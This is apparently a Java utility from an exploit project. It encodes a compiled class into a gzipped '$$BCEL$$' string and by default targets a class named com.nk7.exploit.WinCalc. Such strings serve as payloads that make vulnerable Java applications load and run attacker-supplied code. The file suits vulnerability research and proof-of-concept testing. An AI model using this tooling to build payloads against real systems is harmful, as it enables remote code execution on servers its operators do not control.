package com.nk7.util;

import org.apache.bcel.classfile.Utility;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.util.zip.GZIPOutputStream;

/**
 * 辅助生成 BCEL 字节码字符串
 */
public class BcelEncodeUtil {

    public static String encodeClass(String className) throws Exception {
        String resourcePath = className.replace('.', '/') + ".class";
        try (InputStream in = Thread.currentThread().getContextClassLoader().getResourceAsStream(resourcePath)) {
            if (in == null) {
                throw new IllegalArgumentException("Class not found in classpath: " + resourcePath);
            }
            byte[] bytes = readAllBytes(in);
            byte[] gz = gzip(bytes);
            return "$$BCEL$$" + Utility.encode(gz, false);
        }
    }

    private static byte[] readAllBytes(InputStream in) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) != -1) {
            out.write(buf, 0, n);
        }
        return out.toByteArray();
    }

    private static byte[] gzip(byte[] data) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        try (GZIPOutputStream gz = new GZIPOutputStream(out)) {
            gz.write(data);
        }
        return out.toByteArray();
    }

    public static void main(String[] args) throws Exception {
        String target = args.length > 0 ? args[0] : "com.nk7.exploit.WinCalc";
        String bcelCode = encodeClass(target);
        System.out.println(bcelCode);
    }
}
